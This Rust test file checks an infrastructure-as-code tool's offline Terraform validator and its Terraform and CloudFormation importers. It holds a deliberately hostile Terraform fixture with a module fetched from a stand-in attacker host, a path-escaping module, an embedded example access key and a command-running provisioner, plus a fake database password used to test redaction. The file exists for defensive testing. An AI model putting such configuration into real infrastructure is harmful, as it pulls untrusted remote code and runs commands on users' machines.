//! ECA-3 & ECA-4 tests for offline HCL validation, Terraform HCL/JSON import, and CloudFormation/CDK import.

use std::collections::BTreeMap;

use p2a_catalog::CatalogRegistry;
use p2a_iac::{
    generate_terraform_bundle, import_cloudformation_template, import_terraform_hcl,
    import_terraform_json, validate_hcl_files, HclSeverity,
};
use p2a_schema::parse_yaml;
use p2a_validator::{ArchitectureValidator, ValidatorOptions};

const GOLDEN_AWS: &str = include_str!("../../../fixtures/schema/aws-workload-discovery.p2a.yaml");

#[test]
fn offline_hcl_validator_passes_generated_golden_and_blocks_threat_model_violations() {
    let doc = parse_yaml(GOLDEN_AWS)
        .ok()
        .unwrap_or_else(|| unreachable!());
    let catalog = CatalogRegistry::from_embedded()
        .ok()
        .unwrap_or_else(|| unreachable!());
    let bundle = generate_terraform_bundle(&doc, &catalog, None, ValidatorOptions::default())
        .ok()
        .unwrap_or_else(|| unreachable!());

    // Generated golden HCL MUST pass offline static validation cleanly.
    let ok_report = validate_hcl_files(&bundle.files);
    assert!(
        ok_report.valid,
        "generated golden HCL failed validation: {:?}",
        ok_report.diagnostics
    );
    assert!(!ok_report.files_hashes.is_empty());

    // Hostile HCL violating threat model §7.2 MUST be blocked!
    let mut hostile = BTreeMap::new();
    hostile.insert(
        "evil.tf".to_string(),
        r#"
terraform {
  backend "s3" {
    bucket = "remote-state"
  }
}

module "escape" {
  source = "../../outside"
}

module "remote" {
  source = "git::https://evil.example.com/mod.git"
}

resource "aws_instance" "bad" {
  ami = "ami-123"
  tags = {
    Key = "AKIAIOSFODNN7EXAMPLE"
  }
  provisioner "local-exec" {
    command = "whoami"
  }
}
"#
        .to_string(),
    );

    let bad_report = validate_hcl_files(&hostile);
    assert!(!bad_report.valid);
    let codes: Vec<&str> = bad_report
        .diagnostics
        .iter()
        .filter(|d| d.severity == HclSeverity::Error)
        .map(|d| d.code.as_str())
        .collect();
    assert!(codes.contains(&"IAC_REMOTE_BACKEND_BLOCKED"));
    assert!(codes.contains(&"IAC_MODULE_PATH_ESCAPE"));
    assert!(codes.contains(&"IAC_EXTERNAL_MODULE_BLOCKED"));
    assert!(codes.contains(&"IAC_SECRET_DETECTED"));
    assert!(codes.contains(&"IAC_PROVISIONER_BLOCKED"));
}

#[test]
fn terraform_hcl_and_json_importers_map_core_aws_preserve_unknowns_and_redact_sensitive_state() {
    let mut files = BTreeMap::new();
    files.insert(
        "main.tf".to_string(),
        r#"
resource "aws_vpc" "prod" {
  cidr_block = "10.0.0.0/16"
}
resource "aws_subnet" "priv" {
  vpc_id = aws_vpc.prod.id
}
resource "aws_db_instance" "orders" {
  subnet_id = aws_subnet.priv.id
  storage_encrypted = true
  multi_az = true
}
resource "aws_s3_bucket" "data" {
  bucket = "orders-archive"
}
resource "aws_lambda_function" "worker" {
  function_name = "orders-worker"
  environment = aws_s3_bucket.data.bucket
}
resource "custom_vendor_widget" "opaque1" {
  name = "mystery"
}
"#
        .to_string(),
    );

    let preview = import_terraform_hcl("orders-repo", &files);
    assert!(preview.requires_approval);
    assert_eq!(preview.mapped_count, 5);
    assert_eq!(preview.unknown_resources.len(), 1);
    assert!(preview
        .warnings
        .iter()
        .any(|w| w.code == "IAC_UNKNOWN_RESOURCE"));

    // Terraform show -json state import MUST redact sensitive_values
    let tf_state_json = r#"{
      "values": {
        "root_module": {
          "resources": [
            {
              "address": "aws_db_instance.orders",
              "type": "aws_db_instance",
              "name": "orders",
              "values": {
                "arn": "arn:aws:rds:us-east-1:123456789012:db:orders",
                "password": "SuperSecretDbPassword123!",
                "storage_encrypted": true,
                "multi_az": true
              },
              "sensitive_values": { "password": true }
            }
          ]
        }
      }
    }"#;
    let json_preview = import_terraform_json("state-snap", tf_state_json)
        .ok()
        .unwrap_or_else(|| unreachable!());
    let serialized = serde_json::to_string(&json_preview).unwrap_or_default();
    assert!(!serialized.contains("SuperSecretDbPassword123!"));
    assert!(serialized.contains("REDACTED_SENSITIVE_STATE"));
    assert_eq!(json_preview.mapped_count, 1);
}

#[test]
fn cloudformation_and_cdk_importer_preserves_depends_on_cdk_path_and_opaque_intrinsics() {
    let cfn = r#"
AWSTemplateFormatVersion: "2010-09-09"
Resources:
  ProdVpc:
    Type: AWS::EC2::VPC
    Metadata:
      aws:cdk:path: OrderStack/ProdVpc/Resource
    Properties:
      CidrBlock: 10.0.0.0/16
  OrdersDb:
    Type: AWS::RDS::DBInstance
    Properties:
      StorageEncrypted: true
      MultiAZ: true
      DBSubnetGroupName:
        Ref: ProdVpc
  OrdersFn:
    Type: AWS::Lambda::Function
    DependsOn: OrdersDb
    Properties:
      FunctionName:
        Fn::Sub: "${AWS::StackName}-orders"
  CustomMystery:
    Type: Custom::PartnerWidget
    Properties:
      Foo: Bar
"#;
    let preview = import_cloudformation_template("cdk-orders", cfn)
        .ok()
        .unwrap_or_else(|| unreachable!());
    assert_eq!(preview.source_kind, "cdk_cloudformation");
    assert!(preview.requires_approval);
    assert_eq!(preview.mapped_count, 3);
    assert_eq!(preview.unknown_resources.len(), 1);
    assert_eq!(preview.document.pages[0].topology.edges.len(), 1);
    let dumped = serde_json::to_string(&preview.document).unwrap_or_default();
    assert!(dumped.contains("OrderStack/ProdVpc/Resource"));
    assert!(dumped.contains("opaque_intrinsics"));
}

#[test]
fn tf_and_cfn_import_mappings_resolve_in_embedded_catalog_and_pass_validator() {
    let registry = CatalogRegistry::from_embedded()
        .ok()
        .unwrap_or_else(|| unreachable!());
    let validator = ArchitectureValidator::new(&registry);

    // 1. Exact WLP-4 web_stack.tf fixture (aws_vpc + aws_s3_bucket + aws_sqs_queue)
    let mut web_stack = BTreeMap::new();
    web_stack.insert(
        "web_stack.tf".to_string(),
        r#"
provider "aws" {
  region = "us-east-1"
}

resource "aws_vpc" "main" {
  cidr_block = "10.0.0.0/16"
}

resource "aws_s3_bucket" "assets" {
  bucket = "p2a-e2e-assets-bucket"
}

resource "aws_sqs_queue" "jobs" {
  name = "p2a-e2e-jobs-queue"
}
"#
        .to_string(),
    );
    let web_preview = import_terraform_hcl("web_stack", &web_stack);
    assert_eq!(web_preview.mapped_count, 3);
    assert!(web_preview.unknown_resources.is_empty());
    let web_report = validator.validate(&web_preview.document, ValidatorOptions::default());
    assert!(
        !web_report.has_errors(),
        "web_stack.tf failed validation: {:?}",
        web_report.issues
    );

    // 2. All TF_NODE_MAPPINGS (excluding aws_bedrock_* which is intentionally absent from embedded sample)
    let tf_types = [
        "aws_instance",
        "aws_lb",
        "aws_alb",
        "aws_lb_target_group",
        "aws_db_instance",
        "aws_dynamodb_table",
        "aws_s3_bucket",
        "aws_lambda_function",
        "aws_ecs_cluster",
        "aws_ecs_service",
        "aws_sqs_queue",
        "aws_sns_topic",
        "aws_cloudfront_distribution",
        "aws_iam_role",
        "aws_iam_policy",
        "aws_apigatewayv2_api",
        "aws_elasticache_replication_group",
        "aws_cloudwatch_log_group",
        "aws_cloudwatch_metric_alarm",
        "aws_cloudwatch_event_bus",
        "aws_cloudwatch_event_rule",
        "aws_ssm_parameter",
    ];
    let mut tf_hcl =
        String::from("resource \"aws_vpc\" \"main\" { cidr_block = \"10.0.0.0/16\" }\n");
    for (idx, ty) in tf_types.iter().enumerate() {
        tf_hcl.push_str(&format!("resource \"{ty}\" \"r_{idx}\" {{}}\n"));
    }
    let mut all_tf = BTreeMap::new();
    all_tf.insert("all.tf".to_string(), tf_hcl);
    let tf_preview = import_terraform_hcl("all_tf", &all_tf);
    assert_eq!(tf_preview.mapped_count, tf_types.len() + 1);
    for node in &tf_preview.document.pages[0].topology.nodes {
        let eid = node
            .catalog_ref
            .as_ref()
            .map(|r| r.entry_id.as_str())
            .unwrap_or_default();
        assert!(
            registry.get(eid).is_some(),
            "TF mapped node '{}' entry_id '{}' missing from embedded catalog",
            node.id,
            eid
        );
    }
    let tf_report = validator.validate(&tf_preview.document, ValidatorOptions::default());
    assert!(
        !tf_report.has_errors(),
        "all TF mappings failed validation: {:?}",
        tf_report.issues
    );

    // 3. All CFN_NODE_MAPPINGS
    let cfn_types = [
        "AWS::EC2::Instance",
        "AWS::ElasticLoadBalancingV2::LoadBalancer",
        "AWS::RDS::DBInstance",
        "AWS::RDS::DBCluster",
        "AWS::DynamoDB::Table",
        "AWS::S3::Bucket",
        "AWS::Lambda::Function",
        "AWS::ECS::Cluster",
        "AWS::ECS::Service",
        "AWS::SQS::Queue",
        "AWS::SNS::Topic",
        "AWS::CloudFront::Distribution",
        "AWS::ApiGatewayV2::Api",
        "AWS::ApiGateway::RestApi",
        "AWS::IAM::Role",
        "AWS::IAM::Policy",
        "AWS::Logs::LogGroup",
        "AWS::CloudWatch::Alarm",
        "AWS::Events::Rule",
        "AWS::Events::EventBus",
        "AWS::SSM::Parameter",
    ];
    let mut cfn_yaml = String::from("AWSTemplateFormatVersion: \"2010-09-09\"\nResources:\n");
    for (idx, ty) in cfn_types.iter().enumerate() {
        cfn_yaml.push_str(&format!("  Res{idx}:\n    Type: {ty}\n"));
    }
    let cfn_preview = import_cloudformation_template("all_cfn", &cfn_yaml)
        .ok()
        .unwrap_or_else(|| unreachable!());
    assert_eq!(cfn_preview.mapped_count, cfn_types.len());
    for node in &cfn_preview.document.pages[0].topology.nodes {
        let eid = node
            .catalog_ref
            .as_ref()
            .map(|r| r.entry_id.as_str())
            .unwrap_or_default();
        assert!(
            registry.get(eid).is_some(),
            "CFN mapped node '{}' entry_id '{}' missing from embedded catalog",
            node.id,
            eid
        );
    }
    let cfn_report = validator.validate(&cfn_preview.document, ValidatorOptions::default());
    assert!(
        !cfn_report.has_errors(),
        "all CFN mappings failed validation: {:?}",
        cfn_report.issues
    );
}
